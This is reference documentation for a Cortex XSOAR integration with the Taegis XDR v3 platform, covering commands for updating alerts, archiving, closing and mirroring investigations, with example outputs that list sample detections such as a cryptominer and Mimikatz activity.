
### taegis-update-alert-status

***
Update the resolution status of one or more alerts.

#### Base Command

`taegis-update-alert-status`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| ids | Comma-separated alert IDs. | Required |
| status | New resolution status for the alert(s). Possible values are: FALSE_POSITIVE, NOT_ACTIONABLE, OPEN, TRUE_POSITIVE_BENIGN, TRUE_POSITIVE_MALICIOUS, OTHER, SUPPRESSED. | Required |
| reason | Reason for the status change. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-update-alert-status ids="alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8" status=NOT_ACTIONABLE reason="Updated from Cortex XSOAR"```

#### Context Example

```json
{
    "TaegisXDR": {
        "AlertStatusUpdate": {
            "reason": "feedback updates successfully applied",
            "resolution_status": "SUCCESS"
        }
    }
}
```

#### Human Readable Output

>### Taegis Alert Update
>
>|reason|resolution_status|
>|---|---|
>| feedback updates successfully applied | SUCCESS |

### taegis-archive-investigation

***
Archive an investigation.

#### Base Command

`taegis-archive-investigation`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-archive-investigation id="375d0b2a-f805-43d6-b29c-98d7439e20a3"```

#### Context Example

```json
{
    "TaegisXDR": {
        "ArchivedInvestigation": {
            "id": "375d0b2a-f805-43d6-b29c-98d7439e20a3",
            "result": null,
            "status": "Successfully Archived Investigation",
            "url": "https://ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3"
        }
    }
}
```

#### Human Readable Output

>### Taegis Investigation Archiving
>
>|id|status|url|
>|---|---|---|
>| 375d0b2a-f805-43d6-b29c-98d7439e20a3 | Successfully Archived Investigation | [https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3](https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3) |

### taegis-unarchive-investigation

***
Unarchive a previously archived investigation.

#### Base Command

`taegis-unarchive-investigation`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-unarchive-investigation id="375d0b2a-f805-43d6-b29c-98d7439e20a3"```

#### Context Example

```json
{
    "TaegisXDR": {
        "UnarchivedInvestigation": {
            "id": "375d0b2a-f805-43d6-b29c-98d7439e20a3",
            "result": {
                "id": "375d0b2a-f805-43d6-b29c-98d7439e20a3"
            },
            "status": "Successfully Unarchived Investigation",
            "url": "https://ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3"
        }
    }
}
```

#### Human Readable Output

>### Taegis Investigation Unarchiving
>
>|id|result|status|url|
>|---|---|---|---|
>| 375d0b2a-f805-43d6-b29c-98d7439e20a3 | id: 375d0b2a-f805-43d6-b29c-98d7439e20a3 | Successfully Unarchived Investigation | [https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3](https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3) |

### taegis-update-investigation

***
Update an investigation.

#### Base Command

`taegis-update-investigation`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |
| status | Investigation status. | Optional |
| priority | Investigation priority (1-4). | Optional |
| key_findings | Key findings. | Optional |
| tenant_id | Tenant ID. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-update-investigation id="375d0b2a-f805-43d6-b29c-98d7439e20a3" status=ACTIVE priority=3 key_findings="Updated from Cortex XSOAR"```

#### Context Example

```json
{
    "TaegisXDR": {
        "InvestigationUpdate": {
            "id": "375d0b2a-f805-43d6-b29c-98d7439e20a3",
            "shortId": "INV01461",
            "url": "https://ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3"
        }
    }
}
```

#### Human Readable Output

>### Taegis Investigation
>
>|id|shortId|url|
>|---|---|---|
>| 375d0b2a-f805-43d6-b29c-98d7439e20a3 | INV01461 | [https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3](https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3) |

### taegis-push-assignee-status

***
Push assignee and/or case status to Taegis. Run from an incident; use the form to select requested Assignee and Status, or leave blank to use current incident values. Refresh the incident to see the update reflected.

#### Base Command

`taegis-push-assignee-status`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID (optional; defaults to current incident dbotMirrorId). | Optional |
| tenant_id | Tenant ID (optional; from incident if not set). | Optional |
| assignee_id | Assignee to set in Taegis. Use @customer, @secureworks, or assignee display name (e.g. Sam Johnson). Optional when run from layout button; if omitted, uses current incident assignee. | Optional |
| status | Open status to set in Taegis (ACTIVE, AWAITING_ACTION, OPEN, SUSPENDED). Optional when run from layout button; if omitted, uses current incident status. Possible values are: ACTIVE, AWAITING_ACTION, OPEN, SUSPENDED. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-push-assignee-status id="375d0b2a-f805-43d6-b29c-98d7439e20a3" assignee_id="@customer" status=AWAITING_ACTION```

#### Context Example

```json
{
    "TaegisXDR": {
        "PushAssigneeStatus": {
            "assigneeId": "@customer",
            "id": "375d0b2a-f805-43d6-b29c-98d7439e20a3",
            "message": "Request change confirmed. Assignee and status updated in Taegis: Assignee = @customer; Status = AWAITING_ACTION. Refresh the incident to see the update reflected in Cortex XSOAR.",
            "status": "AWAITING_ACTION"
        }
    }
}
```

#### Human Readable Output

>Request change confirmed. Assignee and status updated in Taegis: Assignee = @customer; Status = AWAITING_ACTION. Refresh the incident to see the update reflected in Cortex XSOAR.

### taegis-close-investigation

***
Close an investigation via closeInvestigation mutation.

#### Base Command

`taegis-close-investigation`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |
| status | Close status (e.g. CLOSED_INCONCLUSIVE, CLOSED_INFORMATIONAL). | Required |
| reason | Close reason / notes (default Closed from Cortex XSOAR). | Optional |
| alerts_resolution_status | Alerts resolution status (e.g. TRUE_POSITIVE_BENIGN). | Optional |
| taegisxdrdetectionstatus | Taegis XDR detection status (same as alertsResolutionStatus; e.g. TRUE_POSITIVE_BENIGN). | Optional |
| tenant_id | Tenant ID. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-close-investigation id="375d0b2a-f805-43d6-b29c-98d7439e20a3" status=CLOSED_INCONCLUSIVE reason="Closed from Cortex XSOAR docs test" alerts_resolution_status=NOT_ACTIONABLE```

#### Context Example

```json
{
    "TaegisXDR": {
        "InvestigationClose": {
            "__typename": "InvestigationV2",
            "closeReason": "Closed from Cortex XSOAR docs test",
            "id": "375d0b2a-f805-43d6-b29c-98d7439e20a3",
            "status": "CLOSED_INCONCLUSIVE",
            "updatedAt": "2026-12-16T00:22:41.706432Z",
            "updatedById": "EXAMPLE0CLIENT0ID0000000000000000@clients",
            "url": "https://ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3"
        }
    }
}
```

#### Human Readable Output

>### Taegis Investigation Closed
>
>|__typename|closeReason|id|status|updatedAt|updatedById|url|
>|---|---|---|---|---|---|---|
>| InvestigationV2 | Closed from Cortex XSOAR docs test | 375d0b2a-f805-43d6-b29c-98d7439e20a3 | CLOSED_INCONCLUSIVE | 2026-12-16T00:22:41.706432Z | EXAMPLE0CLIENT0ID0000000000000000@clients | [https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3](https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3) |

### get-modified-remote-data

***
Get modified remote data for mirroring optimization (automatically called by Cortex XSOAR).

#### Base Command

`get-modified-remote-data`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| lastUpdate | Last update timestamp - automatically provided by Cortex XSOAR. | Optional |

#### Context Output

There is no context output for this command.

### get-remote-data

***
Get remote data for mirroring (automatically called by Cortex XSOAR).

#### Base Command

`get-remote-data`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID (remoteId) - required for manual calls, automatically provided by Cortex XSOAR. | Optional |
| lastUpdate | Last update timestamp - automatically provided by Cortex XSOAR. | Optional |
| tenant_id | Tenant ID. | Optional |

#### Context Output

There is no context output for this command.

### update-remote-system

***
Update remote system for mirroring (automatically called by Cortex XSOAR).

#### Base Command

`update-remote-system`

#### Input

There are no input arguments for this command.

#### Context Output

There is no context output for this command.

### get-mapping-fields

***
Get mapping fields for schema selection (required for mappable integrations).

#### Base Command

`get-mapping-fields`

#### Input

There are no input arguments for this command.

#### Context Output

There is no context output for this command.

### taegis-update-remote-system

***
Manually test update remote system for mirroring.

#### Base Command

`taegis-update-remote-system`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| remoteId | Investigation ID (remoteId). | Required |
| data | Incident data changes (JSON format). | Optional |
| tenant_id | Tenant ID. | Optional |

#### Context Output

There is no context output for this command.

### taegis-get-remote-data

***
Manually test get remote data for mirroring.

#### Base Command

`taegis-get-remote-data`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |
| tenant_id | Tenant ID. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-get-remote-data id="375d0b2a-f805-43d6-b29c-98d7439e20a3"```

#### Context Example

```json
{
    "TaegisXDR": {
        "MirroredInvestigation": {
            "assignee": {
                "id": "@customer",
                "name": "@customer"
            },
            "assignee_id": "@customer",
            "created_at": "2026-12-15T23:28:12.191754Z",
            "created_by": "POV_STUDIO",
            "description": "2026-12-15 - (dev)XSOAR01",
            "id": "375d0b2a-f805-43d6-b29c-98d7439e20a3",
            "key_findings": "Updated from Cortex XSOAR",
            "priority": 3,
            "severity": "High",
            "shortId": "INV01461",
            "status": "AWAITING_ACTION",
            "taegisxdr_type": "case",
            "taegisxdrassignee": "@customer",
            "taegisxdrcasecommentsyncedids": "f08cf559-ad9f-4d13-b5d8-0f07d03ce706",
            "taegisxdrcasedetections": [
                {
                    "created_at": "2026-01-09 09:21:01 UTC",
                    "detector_name": "Antivirus Watchlist",
                    "sensor_type": "ENDPOINT_SENTINELONE",
                    "severity": "High",
                    "status": "OTHER",
                    "threat_score": "7.0",
                    "title": "MINER: xmrig.exe",
                    "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:antivirus:96072:1767950461585:f3e5ef48-0b8a-5110-b4b0-40dabdd53c6c"
                },
                {
                    "created_at": "2026-01-30 12:39:01 UTC",
                    "detector_name": "Taegis Watchlist",
                    "sensor_type": "ENDPOINT_MICROSOFT_ATP",
                    "severity": "Critical",
                    "status": "OTHER",
                    "threat_score": "9.9",
                    "title": "Mimikatz Activity - sekurlsa",
                    "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8"
                }
            ],
            "taegisxdrcaseentities": [
                {
                    "Type": "Process",
                    "Value": "mimikatz.exe",
                    "columnheader1": "Process",
                    "columnheader2": "mimikatz.exe",
                    "type": "Process",
                    "value": "mimikatz.exe"
                },
                {
                    "Type": "IpAddress",
                    "Value": "172.16.23.15",
                    "columnheader1": "IpAddress",
                    "columnheader2": "172.16.23.15",
                    "type": "IpAddress",
                    "value": "172.16.23.15"
                },
                {
                    "Type": "IpAddress",
                    "Value": "fe80::5a37:5a85:cc06:74b4",
                    "columnheader1": "IpAddress",
                    "columnheader2": "fe80::5a37:5a85:cc06:74b4",
                    "type": "IpAddress",
                    "value": "fe80::5a37:5a85:cc06:74b4"
                },
                {
                    "Type": "File",
                    "Value": "mimikatz.exe",
                    "columnheader1": "File",
                    "columnheader2": "mimikatz.exe",
                    "type": "File",
                    "value": "mimikatz.exe"
                },
                {
                    "Type": "Host",
                    "Value": "sro-ki04.sci.local",
                    "columnheader1": "Host",
                    "columnheader2": "sro-ki04.sci.local",
                    "type": "Host",
                    "value": "sro-ki04.sci.local"
                },
                {
                    "Type": "User",
                    "Value": "tom.wall",
                    "columnheader1": "User",
                    "columnheader2": "tom.wall",
                    "type": "User",
                    "value": "tom.wall"
                },
                {
                    "Type": "FileHash",
                    "Value": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                    "columnheader1": "FileHash",
                    "columnheader2": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                    "type": "FileHash",
                    "value": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad"
                },
                {
                    "Type": "Process",
                    "Value": "powershell.exe",
                    "columnheader1": "Process",
                    "columnheader2": "powershell.exe",
                    "type": "Process",
                    "value": "powershell.exe"
                },
                {
                    "Type": "FileHash",
                    "Value": "f4e36ed080e6ea1e4537a4d09bd54b64",
                    "columnheader1": "FileHash",
                    "columnheader2": "f4e36ed080e6ea1e4537a4d09bd54b64",
                    "type": "FileHash",
                    "value": "f4e36ed080e6ea1e4537a4d09bd54b64"
                },
                {
                    "Type": "FileHash",
                    "Value": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b",
                    "columnheader1": "FileHash",
                    "columnheader2": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b",
                    "type": "FileHash",
                    "value": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                },
                {
                    "Type": "File",
                    "Value": "powershell.exe",
                    "columnheader1": "File",
                    "columnheader2": "powershell.exe",
                    "type": "File",
                    "value": "powershell.exe"
                },
                {
                    "Type": "User",
                    "Value": "sci\\tom.wall",
                    "columnheader1": "User",
                    "columnheader2": "sci\\tom.wall",
                    "type": "User",
                    "value": "sci\\tom.wall"
                },
                {
                    "Type": "Host",
                    "Value": "PCNL0009",
                    "columnheader1": "Host",
                    "columnheader2": "PCNL0009",
                    "type": "Host",
                    "value": "PCNL0009"
                },
                {
                    "Type": "File",
                    "Value": "\\Device\\HarddiskVolume2\\Users\\valorie.hopkins\\xmrig.exe",
                    "columnheader1": "File",
                    "columnheader2": "\\Device\\HarddiskVolume2\\Users\\valorie.hopkins\\xmrig.exe",
                    "type": "File",
                    "value": "\\Device\\HarddiskVolume2\\Users\\valorie.hopkins\\xmrig.exe"
                },
                {
                    "Type": "IpAddress",
                    "Value": "fe80::20a5:8a34:4609:6395",
                    "columnheader1": "IpAddress",
                    "columnheader2": "fe80::20a5:8a34:4609:6395",
                    "type": "IpAddress",
                    "value": "fe80::20a5:8a34:4609:6395"
                },
                {
                    "Type": "IpAddress",
                    "Value": "172.16.21.10",
                    "columnheader1": "IpAddress",
                    "columnheader2": "172.16.21.10",
                    "type": "IpAddress",
                    "value": "172.16.21.10"
                },
                {
                    "Type": "User",
                    "Value": "SCI\\valorie.hopkins",
                    "columnheader1": "User",
                    "columnheader2": "SCI\\valorie.hopkins",
                    "type": "User",
                    "value": "SCI\\valorie.hopkins"
                },
                {
                    "Type": "Process",
                    "Value": "bitsadmin.exe (xmrig.exe)",
                    "columnheader1": "Process",
                    "columnheader2": "bitsadmin.exe (xmrig.exe)",
                    "type": "Process",
                    "value": "bitsadmin.exe (xmrig.exe)"
                },
                {
                    "Type": "FileHash",
                    "Value": "991ee21c42ca493ba7e2c5011786867e74070344",
                    "columnheader1": "FileHash",
                    "columnheader2": "991ee21c42ca493ba7e2c5011786867e74070344",
                    "type": "FileHash",
                    "value": "991ee21c42ca493ba7e2c5011786867e74070344"
                }
            ],
            "taegisxdrcasestatus": "AWAITING_ACTION",
            "tags": null,
            "tenant_id": "96072",
            "updated_at": "2026-12-16T00:20:32.776709Z",
            "url": "https://ctpx.secureworks.com/share/29b655ad-c863-4b8e-a563-bd43a2354ac0"
        }
    }
}
```

#### Human Readable Output

>**Investigation ID:** 375d0b2a-f805-43d6-b29c-98d7439e20a3
>**Status:** AWAITING_ACTION
>**Priority:** 3
>**Key Findings:** Updated from Cortex XSOAR...
>**Tenant ID:** 96072

## Incident Mirroring

You can enable incident mirroring between Cortex XSOAR incidents and Taegis XDR v3 corresponding events (available from Cortex XSOAR version 6.0.0).
To set up the mirroring:

1. Enable *Fetching incidents* in your instance configuration.
2. In the *Mirroring Direction* integration parameter, select in which direction the incidents should be mirrored:

    | **Option** | **Description** |
    | --- | --- |
    | None | Turns off incident mirroring. |
    | Incoming | Any changes in Taegis XDR v3 events (mirroring incoming fields) will be reflected in Cortex XSOAR incidents. |
    | Outgoing | Any changes in Cortex XSOAR incidents will be reflected in Taegis XDR v3 events (outgoing mirrored fields). |
    | Incoming And Outgoing | Changes in Cortex XSOAR incidents and Taegis XDR v3 events will be reflected in both directions. |

3. Optional: You can go to the mirroring tags parameter and select the tags used to mark incident entries to be mirrored. Available tags are: Comment Entry Tag To Taegis.
4. Optional: Check the *Close Mirrored XSOAR Incident* integration parameter to close the Cortex XSOAR incident when the corresponding event is closed in Taegis XDR v3.
5. Optional: Check the *Close Mirrored Taegis XDR v3 event* integration parameter to close them when the corresponding Cortex XSOAR incident is closed.

Newly fetched incidents will be mirrored in the chosen direction. However, this selection does not affect existing incidents.
**Important Note:** To ensure the mirroring works as expected, mappers are required, both for incoming and outgoing, to map the expected fields in Cortex XSOAR and Taegis XDR v3.

## Breaking changes from the previous version of this integration - Taegis XDR v3

Taegis XDR v3 replaces **TaegisXDR v2**, which is deprecated. All 21 v2 commands are available in v3 under the same names, and v3 adds **taegis-push-assignee-status**, **taegis-close-investigation**, **taegis-get-remote-data**, **taegis-update-remote-system** and the standard mirroring commands.

When moving from v2 to v3:

* Create a new Taegis XDR v3 instance and point existing playbooks at it. The v3 instance replaces the fixed region list with **API base URL** and **XDR base URL** parameters. Both must be https Taegis endpoints, because the client secret is sent to them.
* Incident mirroring is off by default. Select a **Incident Mirroring Direction**, and enable the close options, to opt in to changes being written to or closed in Taegis.
* The fetch exclusion list for assignees is empty by default.

## Data sent to Taegis XDR

With outgoing mirroring enabled, the following leave Cortex XSOAR and are written to Taegis XDR:

* Incident close notes and the close reason, when **Close the Taegis XDR case when the Cortex XSOAR incident is closed** is enabled.
* The **Taegis XDR Key Findings** field.
* War Room entries that carry the **Comment Entry Tag To Taegis** tag, as case comments.
* Assignee, status, and priority changes.
